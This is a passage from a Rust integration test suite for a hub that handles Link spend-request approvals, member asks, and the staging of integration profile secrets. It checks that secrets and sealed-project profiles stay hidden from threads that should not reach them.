                    let only: serde_json::Map<String, Value> = hold.iter().map(|hold| ("pill_hold".to_owned(), json!(hold))).collect();
                    assert_eq!(told, only, "{argv:?} apart: {apart}, thread {thread}, printed {printed:?}");
                }
            }
            // One whole but for another request than the one named, and one
            // that names none.
            let told = h.prints(0, id, yes("lsrq_589", json!(2_500))).await.unwrap();
            assert_eq!((told.get("pill_hold"), told.len()), (hold.map(|hold| json!(hold)).as_ref(), usize::from(hold.is_some())), "{id}: {told:?}");
            let told = h.ran(0, &["spend-request", "create", id, "--filter-output", "context"], yes(id, json!(2_500))).await.unwrap();
            assert!(told.is_empty(), "create names no request: {told:?}");
        }
        assert_eq!(all().await, before, "nothing is written, apart: {apart}");
    }

    let db = rusqlite::Connection::open(&h.record).unwrap();
    db.busy_timeout(Duration::from_secs(5)).unwrap();
    let ask = before.0[3][0].id.as_str();
    let kept: String = db.query_row("SELECT body FROM r_ask WHERE id = ?1", [ask], |row| row.get(0)).unwrap();
    db.execute("UPDATE r_ask SET body = json_set(body, '$.title', 7) WHERE id = ?1", [ask]).unwrap();
    for thread in [0, 1] {
        let told = h.ran(thread, &["spend-request", "retrieve", open, "--filter-output", "status"], "approved".into()).await.unwrap();
        assert_eq!((told.get("pill_hold"), told.len()), (Some(&json!("asks_unread")), 1), "{told:?}");
    }
    db.execute("UPDATE r_ask SET body = ?2 WHERE id = ?1", [ask, &kept]).unwrap();
    assert_eq!(all().await, before);
}

/// A yes of Link's kept on an ask with no answer, that the member then said no
/// to: no word at all from Link on the cancel does not lose it. The ask goes on
/// saying that Link let it through, and that its cancel is not confirmed, and so
/// does the Inbox.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_yes_kept_on_an_ask_is_not_lost_for_want_of_a_word() {
    let h = LinkHub::start("integrations-link-kept-yes").await;
    let id = "lsrq_918";
    h.says(0, id, "pending_approval").await.unwrap();
    let ask = h.asks(id).await[0].id.clone();
    let yes = pill_proto::AskSpendStatus { ask: ask.clone(), spend_request_id: id.into(), approval_status: "approved".into(), next_action: None, expires_at: None, amount: Some(3_000), currency: None, vendor: None };
    h.hub.record.hub("a-kept-yes", pill_proto::Command::HubAskSpendStatus(yes)).await.unwrap();
    assert_eq!(h.asks(id).await[0].state, pill_proto::AskState::Open, "for other terms, so it answers nothing");
    h.hub.way.send(h.owner.clone(), None, "ask.answer", json!({ "ask": ask, "part": "spend", "value": { "kind": "no" }, "through": "the app" }), vec![]).await.unwrap();
    let came = async {
        while h.after_no(id).await.1.is_none() {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    };
    tokio::time::timeout(QUICK, came).await.expect("the no is carried out");
    assert!(h.payments().await.iter().any(|p| p.references[0] == id && p.summary.contains("not confirmed as cancelled")));
    assert_eq!(h.after_no(id).await, ("requires_action".to_owned(), Some("cancel_unconfirmed".to_owned()), vec![format!("spend-cancel-unconfirmed:{ask}")]));
}

/// A hub of before one Link let through was told apart said `requires_action`
/// of any denied request whose cancel was not confirmed, its step ending in
/// nothing. Such a row is no word that Link let it through: tried again with no
/// word, it is said to have only waited, and the Inbox hears nothing. Link's yes
/// found then is told as any other.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_denied_link_request_kept_by_an_older_hub_is_not_taken_for_let_through() {
    let h = LinkHub::start("integrations-link-older-unconfirmed").await;
    for (id, printed) in [("lsrq_919", "pending_approval"), ("lsrq_920", "approved")] {
        h.says(0, id, "pending_approval").await.unwrap();
        let ask = h.asks(id).await[0].id.clone();
        let came = async || {
            let came = async {
                while h.after_no(id).await.1.is_none() {
                    tokio::time::sleep(Duration::from_millis(20)).await;
                }
            };
            tokio::time::timeout(QUICK, came).await.expect("what came of the no is said");
        };
        h.hub.way.send(h.owner.clone(), None, "ask.answer", json!({ "ask": ask, "part": "spend", "value": { "kind": "no" }, "through": "the app" }), vec![]).await.unwrap();
        came().await;
        let step = pill_proto::SpendNextAction { kind: "cancel_unconfirmed".into(), display_message: Some("Check the payment in Link.".into()), action_url: None, resolution: None };
        let older = pill_proto::AskSpendStatus { ask: ask.clone(), spend_request_id: id.into(), approval_status: "requires_action".into(), next_action: Some(step), expires_at: None, amount: None, currency: None, vendor: None };
        h.hub.record.hub(format!("an-older-hubs:{id}"), pill_proto::Command::HubAskSpendStatus(older)).await.unwrap();
        assert_eq!(h.after_no(id).await, ("requires_action".to_owned(), None, vec![]), "{id}: as it was kept");
        h.says(0, id, printed).await.unwrap();
        came().await;
        let (status, told) = if printed == "approved" { ("requires_action", vec![format!("spend-cancel-unconfirmed:{ask}")]) } else { ("pending_approval", vec![]) };
        assert_eq!(h.after_no(id).await, (status.to_owned(), Some("cancel_unconfirmed".to_owned()), told), "{id}");
    }
}

/// A call that waits on a request (`--interval`, `--format json`) prints a list
/// of what it said each time, the oldest first: it is gone by as it stood last,
/// as the thread goes by it. Its yes settles its ask, is held when it is for
/// other terms, and is said to be none where the member said no.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_wait_is_gone_by_as_the_request_stood_last() {
    let h = LinkHub::start("integrations-link-waited").await;
    for (n, listed) in [false, true].into_iter().enumerate() {
        let waited = |id: &str, amount: i64| {
            let pending = link_pending(id, &json!(2_500), "usd");
            let mut yes = link_pending(id, &json!(amount), "usd");
            yes["status"] = json!("approved");
            let all = json!([pending, pending, yes]);
            if listed { json!({ "data": all }).to_string() } else { all.to_string() }
        };
        let (open, other, denied) = (format!("lsrq_55{n}"), format!("lsrq_55{}", 2 + n), format!("lsrq_55{}", 4 + n));
        for id in [&open, &other, &denied] {
            h.says(0, id, "pending_approval").await.unwrap();
        }
        let told = h.prints(0, &open, waited(&open, 2_500)).await.unwrap();
        assert_eq!(told.get("pill_hold"), None, "{told:?}");
        assert_eq!(h.asks(&open).await[0].state, pill_proto::AskState::Answered);
        assert_eq!(h.payments().await.iter().find(|p| p.references[0] == open).unwrap().status, pill_proto::OutwardActionStatus::Resolved);

        let told = h.prints(0, &other, waited(&other, 3_000)).await.unwrap();
        assert_eq!(told.get("pill_hold"), Some(&json!("terms_changed")), "{told:?}");
        assert_eq!(h.asks(&other).await[0].state, pill_proto::AskState::Open);

        let ask = h.asks(&denied).await[0].id.clone();
        h.hub.way.send(h.owner.clone(), None, "ask.answer", json!({ "ask": ask, "part": "spend", "value": { "kind": "no" }, "through": "the app" }), vec![]).await.unwrap();
        let told = h.prints(0, &denied, waited(&denied, 2_500)).await.unwrap();
        assert_eq!(told.get("pill_hold"), Some(&json!("denied_in_inbox")), "{told:?}");
    }
}

/// A request's asks that cannot be read are no word that nobody was asked:
/// nothing is raised, no payment is written, and the thread is told not to
/// go by Link's word. Read again, the request has the one ask it had.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_request_whose_asks_cannot_be_read_is_left_alone() {
    let h = LinkHub::start("integrations-link-unread").await;
    let id = "lsrq_470";
    let asked = h.says(0, id, "pending_approval").await.unwrap();
    assert_eq!(asked["pill_auto_resume"], true, "{asked:?}");
    h.says(0, id, "approved").await.unwrap();
    let (asks, payments) = (h.asks(id).await, h.payments().await);
    assert_eq!((asks.len(), asks[0].state), (1, pill_proto::AskState::Answered));
    assert_eq!((payments.len(), payments[0].status), (1, pill_proto::OutwardActionStatus::Resolved));

    let db = rusqlite::Connection::open(&h.record).unwrap();
    db.busy_timeout(Duration::from_secs(5)).unwrap();
    let ask = asks[0].id.as_str();
    let kept: String = db.query_row("SELECT body FROM r_ask WHERE id = ?1", [ask], |row| row.get(0)).unwrap();
    db.execute("UPDATE r_ask SET body = json_set(body, '$.title', 7) WHERE id = ?1", [ask]).unwrap();
    for (thread, status) in [(0, "pending_approval"), (1, "pending_approval"), (0, "approved"), (0, "cancelled")] {
        let told = h.says(thread, id, status).await.unwrap();
        let hold = (status != "cancelled").then(|| json!("asks_unread"));
        assert_eq!((told.get("pill_hold"), told.len()), (hold.as_ref(), usize::from(hold.is_some())), "{status}: {told:?}");
    }
    assert_eq!(h.payments().await, payments, "nothing is written of it");
    db.execute("UPDATE r_ask SET body = ?2 WHERE id = ?1", [ask, &kept]).unwrap();
    assert_eq!(h.asks(id).await, asks);

    let told = h.says(1, id, "pending_approval").await.unwrap();
    assert_eq!((told.get("pill_ask_id"), told.get("pill_hold"), told.get("pill_auto_resume")), (asked.get("pill_ask_id"), None, None), "{told:?}");
    assert_eq!((h.asks(id).await, h.payments().await), (asks, payments));
}

/// An ask the record refuses to take (it has one that was not seen, or is being
/// copied for a move, as here) is raised by nobody: the thread is told of the
/// payment there is for the request alone, and only where it may see it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_link_ask_the_record_refuses_names_the_payment_only_to_a_thread_that_may_see_it() {
    let h = LinkHub::start("integrations-link-ask-refused").await;
    let id = "lsrq_590";
    let by = pill_proto::Actor::Thread { thread: h.threads[0].clone() };
    h.hub.way.send(by, None, "outward.record", json!({ "kind": "payment", "counterparty": "Example Shop", "references": [id], "summary": "Its own words" }), vec![]).await.unwrap();
    let payments = h.payments().await;
    assert_eq!(payments.len(), 1);
    let refused = async |thread: usize| {
        h.hub.record.freeze(true).await;
        let told = h.says(thread, id, "pending_approval").await.unwrap();
        h.hub.record.freeze(false).await;
        assert_eq!((h.asks(id).await.len(), h.payments().await), (0, payments.clone()), "nothing is written: {told:?}");
        told
    };
    let named: serde_json::Map<String, Value> = [("pill_outward_id".to_owned(), json!(payments[0].id))].into_iter().collect();
    assert_eq!(refused(0).await, named, "its own");
    assert_eq!(refused(1).await, named, "another's, that it may see");

    let made = h.hub.way.send(h.owner.clone(), None, "project.create", json!({ "name": "Project B" }), vec![]).await.unwrap();
    let pill_proto::Output::Created { row, .. } = made.output else { panic!("{:?}", made.output) };
    h.hub.way.send(h.owner.clone(), None, "thread.move", json!({ "thread": h.threads[1], "project": row.id }), vec![]).await.unwrap();
    assert!(refused(1).await.is_empty(), "another project's thread");
    assert_eq!(refused(0).await, named, "its own still");

    // It was the ask that was refused: taken now, it is raised.
    let told = h.says(1, id, "pending_approval").await.unwrap();
    let asks = h.asks(id).await;
    assert_eq!((asks.len(), told.get("pill_ask_id"), told.get("pill_outward_id")), (1, Some(&json!(asks[0].id)), None), "{told:?}");
}

/// A final status the record does not take is sent again until it does, on
/// each way it is found: the thread's own call and the hub's poll, both with
/// the request's lapse long past, and the member's check, which says so.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_final_link_status_the_record_did_not_take_is_sent_again() {
    let mut w = link_world("integrations-proxy-link-owed").await;
    let answered = |w: &mut World, ask: &Value, said: &str| {
        let row = wait("the ask answered", QUICK, || Some(link_row(w, "ask", ask)).filter(|row| row["state"] == "answered"));
        assert_eq!(row["parts"][0]["answer"]["value"]["kind"].as_str(), Some(said), "{row}");
    };

    // The thread's own call: expired, a minute ago.
    let ran = link_call(&mut w, "retrieve", "lsrq_500", link_pending("lsrq_500", &json!(2_500), "usd")).await;
    let ask = ran["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let expired = json!({ "id": "lsrq_500", "status": "expired", "amount": 2_500, "currency": "usd", "expires_at": now_ms() - 60_000 });
    let busy = AskBusy::of(&w, &ask);
    let ran = link_call(&mut w, "retrieve", "lsrq_500", expired.clone()).await;
    assert_eq!((ran["pill_auto_resume"].as_bool(), &ran["pill_ask_id"]), (Some(true), &ask), "{ran}");
    assert_eq!(link_row(&mut w, "ask", &ask)["state"], "open");
    busy.over();
    w.studio_runs(&json!([expired]).to_string()).await;
    answered(&mut w, &ask, "no");

    // The hub's own poll, whose watch had six seconds left.
    let mut pending = link_pending("lsrq_501", &json!(2_500), "usd");
    pending["expires_at"] = json!(now_ms() - 20_000);
    let ran = link_call(&mut w, "retrieve", "lsrq_501", pending).await;
    let ask = ran["pill_ask_id"].clone();
    let yes = json!([{ "id": "lsrq_501", "status": "approved", "amount": 2_500, "currency": "usd" }]).to_string();
    let busy = AskBusy::of(&w, &ask);
    w.studio_runs(&yes).await;
    let order = tokio::time::timeout(QUICK, w.studio.until("the second look", order_of)).await.expect("asked again, past its lapse");
    assert_eq!(link_row(&mut w, "ask", &ask)["state"], "open", "not taken yet");
    busy.over();
    let ran = IntegrationRunOutput { exit_code: Some(0), stdout: yes, stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 9, live_view_url: None };
    w.studio.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Ran(ran) })).await;
    // Found while an end is owed, it is asked about twice.
    w.studio_runs(&json!([{ "id": "lsrq_501", "status": "approved", "amount": 2_500, "currency": "usd" }]).to_string()).await;
    answered(&mut w, &ask, "yes");

    // The member's check, with no watch: told it was not kept, and sent again.
    let ran = link_call(&mut w, "retrieve", "lsrq_502", link_pending("lsrq_502", &json!(2_500), "usd")).await;
    let ask = ran["pill_ask_id"].clone();
    link_left_alone(&mut w, "its watch ended at its first look").await;
    let yes = json!([{ "id": "lsrq_502", "status": "approved", "amount": 2_500, "currency": "usd" }]).to_string();
    let busy = AskBusy::of(&w, &ask);
    let checked = link_check(&w, ask.as_str().unwrap());
    w.studio_runs(&yes).await;
    let refused = checked.await.unwrap().expect_err("never said to be settled");
    assert!(refused.contains("was not kept on its ask"), "{refused}");
    busy.over();
    for _ in 0..2 {
        w.studio_runs(&yes).await;
    }
    answered(&mut w, &ask, "yes");
}

/// MCP tool parity Wave 1, Step 4 (P1-1): a thread's ask to keep a
/// profile's secret never carries the value. Asked of the member, what he
/// pastes is staged under a name unique to that ask that the hub keeps for
/// itself: never listed to a thread, never a `secret_ref` a thread may
/// name. His yes sends it to the profile's machine alone and drops it; a no
/// drops it as well; an answer in words is never taken for a secret, and
/// nothing is sent.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_threads_profile_secret_is_staged_for_its_ask_alone_and_dropped_when_it_ends() {
    const SECRET: &str = "wJalrXUtnFEMI-K7MDENG-bPxRfiCYSTAGEDKEY";
    let mut w = World::open("integrations-proxy-tp1-staged", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    w.client.done("integration.connect", json!({ "integration_id": "aws", "default_node": studio }));
    let signed = w.client.created("integration.profile_add", json!({ "integration_id": "aws", "name": "Work", "slug": "work", "fields": { "access_key_id": "AKIAEXAMPLE" } }));
    w.hub.signed_in(&signed);
    let staged_names = |w: &mut World| -> Vec<String> {
        let listed = w.client.get("read", json!({ "name": "secrets.list", "args": {} }));
        listed["secrets"].as_array().unwrap().iter().filter_map(|s| s["name"].as_str()).filter(|n| n.starts_with(pill_proto::INTEGRATION_SETUP_SECRET_PREFIX)).map(str::to_owned).collect()
    };

    // A value is refused outright, never dropped unsaid.
    let refused = w.refused("integration_profile_secret_set", json!({ "integration_id": "aws", "profile_id": "work", "field": "secret_access_key", "secrets": { "secret_access_key": SECRET } })).await;
    assert!(refused.contains("never sends a secret's value"), "{refused}");

    // Asked of the member: the ask's own secret part names a staged secret.
    let call = w.call("integration_profile_secret_set", json!({ "integration_id": "aws", "profile_id": "work", "field": "secret_access_key" })).await;
    let raised: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    let ask = raised["output"]["ask"].clone();
    let part_of = |ask: &Value, kind: &str| ask["parts"].as_array().unwrap().iter().find(|p| p["spec"]["kind"] == kind || p["kind"] == kind).map(|p| p["id"].as_str().unwrap().to_owned()).unwrap_or_else(|| panic!("no {kind} part: {ask}"));
    let (secret_part, change_part) = (part_of(&ask, "secret"), part_of(&ask, "change"));
    let name = ask["parts"].as_array().unwrap().iter().find_map(|p| p["spec"]["name"].as_str().or(p["name"].as_str())).unwrap().to_owned();
    assert!(name.starts_with(pill_proto::INTEGRATION_SETUP_SECRET_PREFIX), "{name}");

    // He pastes it: kept for the ask alone. No thread is told of it, names
    // it as its `secret_ref`, or reads it into a job.
    w.client.done("ask.answer", json!({ "ask": ask["id"], "part": secret_part, "value": { "kind": "given", "secret": SECRET } }));
    assert_eq!(staged_names(&mut w), vec![name.clone()], "kept while the ask waits");
    let call = w.call("secrets_list", json!({})).await;
    assert!(!w.result(&call).await.content.contains(&name), "never listed to a thread");
    let refused = w.refused("integration_profile_secret_set", json!({ "integration_id": "aws", "profile_id": "work", "field": "secret_access_key", "secret_ref": name })).await;
    assert!(refused.contains("no secret this thread may name"), "{refused}");
    // Review 2 (R2-P2-1): nor named by what reads a credential from the
    // keys by its name: an account's credential, or a connection's.
    let refused = w.refused("account_add", json!({ "name": "Staged", "provider": "openai", "kind": "key", "format": "openai", "address": "https://api.openai.com/v1", "credential": name })).await;
    // Refused as any key the thread does not reach is (#34851 P2-2).
    assert!(refused.contains("names no kept secret this thread reaches") && !refused.contains(SECRET), "{refused}");
    let refused = w.refused("connection_make", json!({ "name": "Staged reader", "runs_on": { "on": "kind", "kind": "any" }, "backend": { "type": "cli", "program": "a-tool" }, "credential": name })).await;
    assert!(refused.contains("keeps for itself") && !refused.contains(SECRET), "{refused}");
    assert_eq!(staged_names(&mut w), vec![name.clone()], "still the ask's alone");

    // His no: nothing sent, and the staged secret is dropped.
    w.client.done("ask.answer", json!({ "ask": ask["id"], "part": change_part, "value": { "kind": "no" } }));
    assert!(staged_names(&mut w).is_empty(), "dropped on his no");

    // Asked again: his paste and yes send it to the studio alone, by
    // variable, and drop it.
    let call = w.call("integration_profile_secret_set", json!({ "integration_id": "aws", "profile_id": "work", "field": "secret_access_key" })).await;
    let raised: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    let ask = raised["output"]["ask"].clone();
    let (secret_part, change_part) = (part_of(&ask, "secret"), part_of(&ask, "change"));
    w.client.done("ask.answer", json!({ "ask": ask["id"], "part": secret_part, "value": { "kind": "given", "secret": SECRET } }));
    let mut client = w.hub.client();
    let yes = json!({ "ask": ask["id"], "part": change_part, "value": { "kind": "yes" } });
    let answered = tokio::task::spawn_blocking(move || client.cmd("ask.answer", yes));
    let order = w.studio_answers(IntegrationResult::SecretsSaved { saved: vec!["AWS_SECRET_ACCESS_KEY".into()] }).await;
    let IntegrationOp::ProfileSecretSet { secrets, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(secrets.0.get("AWS_SECRET_ACCESS_KEY").map(String::as_str), Some(SECRET));
    answered.await.unwrap().unwrap();
    assert!(staged_names(&mut w).is_empty(), "dropped once sent");

    // Answered in words: never taken for a secret, nothing sent.
    let call = w.call("integration_profile_secret_set", json!({ "integration_id": "aws", "profile_id": "work", "field": "secret_access_key" })).await;
    let raised: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    let ask = raised["output"]["ask"].clone();
    let (secret_part, change_part) = (part_of(&ask, "secret"), part_of(&ask, "change"));
    let _ = w.client.cmd("ask.answer", json!({ "ask": ask["id"], "part": secret_part, "value": { "kind": "text", "text": "it is in the shared vault" } }));
    let refused = w.client.cmd("ask.answer", json!({ "ask": ask["id"], "part": change_part, "value": { "kind": "yes" } })).unwrap_err();
    assert!(refused.to_string().contains("No secret was given"), "{refused}");
    assert!(staged_names(&mut w).is_empty());

    // Withdrawn while its pasted secret is kept: dropped at once, as the
    // withdrawal is answered, with no wait.
    let call = w.call("integration_profile_secret_set", json!({ "integration_id": "aws", "profile_id": "work", "field": "secret_access_key" })).await;
    let raised: Value = serde_json::from_str(&w.result(&call).await.content).unwrap();
    let ask = raised["output"]["ask"].clone();
    let secret_part = part_of(&ask, "secret");
    w.client.done("ask.answer", json!({ "ask": ask["id"], "part": secret_part, "value": { "kind": "given", "secret": SECRET } }));
    assert_eq!(staged_names(&mut w).len(), 1, "kept while the ask waits");
    w.client.done("ask.withdraw", json!({ "ask": ask["id"] }));
    assert!(staged_names(&mut w).is_empty(), "kept after its withdrawal");
}

/// MCP tool parity Wave 1, Review 2 (R2-P2-2): a profile moved from a Git
/// account is held to that account's reach as it was
/// (`git_config.legacy_reach`) by a thread's setup tools and asks too, as
/// `record.rows` holds it: one reaching a sealed project alone is, to a
/// thread outside it, told as a profile that is not there, word for word,
/// before its machine is weighed. The member reads it whole.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_moved_profile_past_a_threads_reach_is_no_profile_to_its_setup_tools() {
    let mut w = World::open("integrations-proxy-tp1-moved-reach", &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE], Runs::Laptop).await;
    let studio = w.studio_id.clone();
    let sealed = w.client.created("project.create", json!({ "name": "Client A" }));
    let compartment = w.client.created("compartment.create", json!({ "name": "Client A work", "sealed": true }));
    w.client.done("project.set_compartment", json!({ "project": sealed, "compartment": compartment }));
    // Added on the Git screen, it moves at once; then it reaches the
    // sealed project alone.
    let account = w.client.created("git_account.add", json!({ "forge": "github", "host": "github.com", "login": "vault-bot", "sign_in": { "kind": "cli", "node": studio } }));
    w.client.done(
        "reach.set",
        json!({ "target": { "kind": "git_account", "git_account": account }, "reach": { "projects": { "kind": "only", "projects": [sealed] }, "threads": { "kind": "none" }, "lines": [], "except": [] } }),
    );
    let rows = w.client.get("read", json!({ "name": "record.rows", "args": { "collection": "integration_profiles" } }));
    let listed = rows.get("rows").cloned().unwrap_or(rows.clone());
    let moved = listed.as_array().unwrap().iter().find(|row| row["integration_id"] == "github").unwrap_or_else(|| panic!("moved: {rows}")).clone();
    let (slug, id) = (moved["slug"].as_str().unwrap().to_owned(), moved["id"].as_str().unwrap().to_owned());
    assert_eq!(moved["git_config"]["legacy_reach"]["projects"]["projects"], json!([sealed]), "{moved}");

    // Every setup tool and ask, by its slug or its id, is told what a
    // profile that is not there is told.
    let calls = |profile: &str| {
        [
            ("integration_profile_test", json!({ "integration_id": "github", "profile_id": profile })),
            ("integration_owner_step", json!({ "integration_id": "github", "profile_id": profile, "step": "check" })),
            ("integration_owner_step_start", json!({ "integration_id": "github", "profile_id": profile, "step": "login" })),
            ("integration_profile_secrets_status", json!({ "integration_id": "github", "profile_id": profile })),
            ("integration_profile_secret_set", json!({ "integration_id": "github", "profile_id": profile, "field": "token" })),
            ("integration_profile_secret_clear", json!({ "integration_id": "github", "profile_id": profile, "keys": ["GH_TOKEN"] })),
            // TP-4 Extra Round 1 (P2-B): a hosted server's sign-in started
            // for the owner, the same answer word for word.
            ("integration_remote_mcp_oauth_start", json!({ "integration_id": "github", "profile_id": profile, "callback_origin": "https://hub.tail" })),
        ]
    };
    for (tool, args) in calls("nobody-here") {
        let absent = w.refused(tool, args).await;
        assert!(absent.contains("no profile") && absent.contains("nobody-here"), "{tool}: {absent}");
        for named in [slug.as_str(), id.as_str()] {
            let args = calls(named).into_iter().find(|(t, _)| *t == tool).unwrap().1;
            let hidden = w.refused(tool, args).await;
            assert_eq!(hidden.replace(named, "nobody-here"), absent, "{tool} by {named}: told apart from one not there");
            assert!(!hidden.contains(studio.as_str()) && !hidden.contains("another machine"), "{tool}: {hidden}");
        }
    }
    // Nothing was asked of the member.
    let asks = w.client.get("read", json!({ "name": "record.rows", "args": { "collection": "asks" } }));
    assert!(!asks.to_string().contains("integration.profile_secret"), "{asks}");
}

/// `itm_01M9YVX12JC1JJW4ZJKC4MR3KR` (Review 2 `#45224` P1, audit `#45267`):
/// a thread's owner step naming no profile, where a profile is kept under
/// the `default` slug, is that profile's, and so is the machine weighed for
/// the thread: run there, that very profile named, while the thread may set
/// an integration up on it; refused once its place is kept for a sealed
/// compartment the thread is outside, never run there behind the
/// connection's machine the thread may use, nor anywhere else.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_threads_step_naming_no_profile_is_held_to_the_kept_default_profiles_machine() {
    let mut w = World::open(
        "integrations-proxy-default-sealed-node",
        &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_RUNTIME_V3_FEATURE, INTEGRATION_OWNER_STEP_STREAM_FEATURE],
        Runs::Laptop,
    )
    .await;
    let (studio, laptop) = (w.studio_id.clone(), w.laptop_id.clone());
    // The connection's machine is the laptop, one the thread may use; the
    // `default` profile is kept on the studio.
    w.client.done("integration.connect", json!({ "integration_id": "stripe-link", "default_node": laptop }));
    let default = w.client.created("integration.profile_add", json!({ "integration_id": "stripe-link", "name": "Default", "slug": "default", "provider": "payments", "capability_tier": "admin", "node": studio }));

    // While the thread may set an integration up on the studio: run there,
    // as the `default` profile, its check kept on its row.
    let call = w.call("integration_owner_step", json!({ "integration_id": "stripe-link", "step": "probe" })).await;
    let order = w.studio_answers(IntegrationResult::Probed { found: true, ok: false, reason: Some("not signed in".into()) }).await;
    let IntegrationOp::Probe { run, .. } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(run.profile, "default");
    let result = w.result(&call).await;
    assert_eq!(result.error, None, "{}", result.content);
    let row = w.client.get("row", json!({ "kind": "integration_profile", "id": default }))["row"].clone();
    assert_eq!(row["auth_state"], "expired", "{row}");

    // The studio's place kept for a sealed compartment the thread is
    // outside: no machine the thread may set an integration up on.
    let places = w.client.get("rows", json!({ "kind": "place" }));
    let place = places.as_array().unwrap().iter().map(|row| row["row"].clone()).find(|row| row["node"].as_str() == Some(studio.as_str())).unwrap_or_else(|| panic!("the studio's place: {places}"))["id"].as_str().unwrap().to_owned();
    let compartment = w.client.created("compartment.create", json!({ "name": "Client A", "sealed": true }));
    let project = w.client.created("project.create", json!({ "name": "Client A work" }));
    w.client.done("project.set_compartment", json!({ "project": project, "compartment": compartment }));
    w.client.done("reach.set", json!({ "target": { "kind": "place", "place": place }, "reach": { "projects": { "kind": "compartments", "compartments": [compartment] }, "threads": { "kind": "none" } } }));
    for (tool, args) in [
        ("integration_owner_step", json!({ "integration_id": "stripe-link", "step": "probe" })),
        ("integration_owner_step", json!({ "integration_id": "stripe-link", "step": "login" })),
        ("integration_owner_step_start", json!({ "integration_id": "stripe-link", "step": "login" })),
    ] {
        let refused = w.refused(tool, args.clone()).await;
        assert!(refused.contains("is no machine this thread may set an integration up on") && refused.contains(studio.as_str()), "{tool} {args}: {refused}");
    }
    assert!(tokio::time::timeout(Duration::from_millis(500), w.studio.until("an order", order_of)).await.is_err(), "nothing refused was sent to the studio");
    assert!(tokio::time::timeout(Duration::from_millis(500), w.laptop.until("an order", order_of)).await.is_err(), "nor to the connection's machine");
}

/// `itm_01M9YVX12JC1JJW4ZJKC4MR3KR` (Review 2 `#45224` P1, audit `#45267`):
/// a profile moved from a Git account under the `default` slug, past a
/// thread's reach, is no profile to its owner steps naming none either:
/// told as one that is not there, before its machine is weighed, never run
/// as a bare `default` folder on its machine, nor on another one named
/// (review `#92386` P2), each refused in the same words. While the thread
/// sees it, another machine named is a setup of its own there.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_moved_default_profile_past_a_threads_reach_is_none_to_a_step_naming_no_profile() {
    let mut w = World::open(
        "integrations-proxy-moved-default",
        &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_OWNER_STEP_STREAM_FEATURE],
        Runs::LaptopHosts,
    )
    .await;
    let (studio, laptop) = (w.studio_id.clone(), w.laptop_id.clone());
    let sealed = w.client.created("project.create", json!({ "name": "Client A" }));
    let compartment = w.client.created("compartment.create", json!({ "name": "Client A work", "sealed": true }));
    w.client.done("project.set_compartment", json!({ "project": sealed, "compartment": compartment }));
    // Signed in as `default`: it moves under that slug.
    let account = w.client.created("git_account.add", json!({ "forge": "github", "host": "github.com", "login": "default", "sign_in": { "kind": "cli", "node": studio } }));
    let moved_row = |w: &mut World| {
        let rows = w.client.get("read", json!({ "name": "record.rows", "args": { "collection": "integration_profiles" } }));
        let listed = rows.get("rows").cloned().unwrap_or(rows.clone());
        listed.as_array().unwrap().iter().find(|row| row["integration_id"] == "github").unwrap_or_else(|| panic!("moved: {rows}")).clone()
    };

    // While the thread sees it: the laptop named is a setup of its own
    // there, the kept profile's row untouched.
    let before = moved_row(&mut w);
    assert_eq!(before["slug"], "default", "{before}");
    for (tool, step) in [("integration_owner_step", "probe"), ("integration_owner_step", "login"), ("integration_owner_step_start", "login")] {
        let call = w.call(tool, json!({ "integration_id": "github", "step": step, "node_id": laptop })).await;
        let order = tokio::time::timeout(QUICK, w.laptop.until("the laptop's order", order_of)).await.unwrap_or_else(|_| panic!("the laptop is asked: {tool} {step}"));
        let (run, result) = match &order.op {
            IntegrationOp::Probe { run, .. } => (run, IntegrationResult::Probed { found: true, ok: false, reason: Some("not signed in".into()) }),
            IntegrationOp::OwnerStep { run, .. } => {
                (run, IntegrationResult::Ran(IntegrationRunOutput { exit_code: Some(0), stdout: "{}\n".into(), stdout_base64: None, stdout_spool: None, stdout_spool_error: None, stderr: String::new(), truncated: false, duration_ms: 3, live_view_url: None }))
            }
            IntegrationOp::OwnerStepStart { session_id, run, .. } => (run, IntegrationResult::OwnerStepStarted { session_id: session_id.clone() }),
            other => panic!("{other:?}"),
        };
        assert_eq!(run.profile, "default", "{tool} {step}");
        w.laptop.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result })).await;
        let result = w.result(&call).await;
        assert_eq!(result.error, None, "{tool} {step}: {}", result.content);
    }
    assert_eq!(moved_row(&mut w), before, "another machine's steps are never kept on the profile's row");

    // Then it reaches the sealed project alone.
    w.client.done(
        "reach.set",
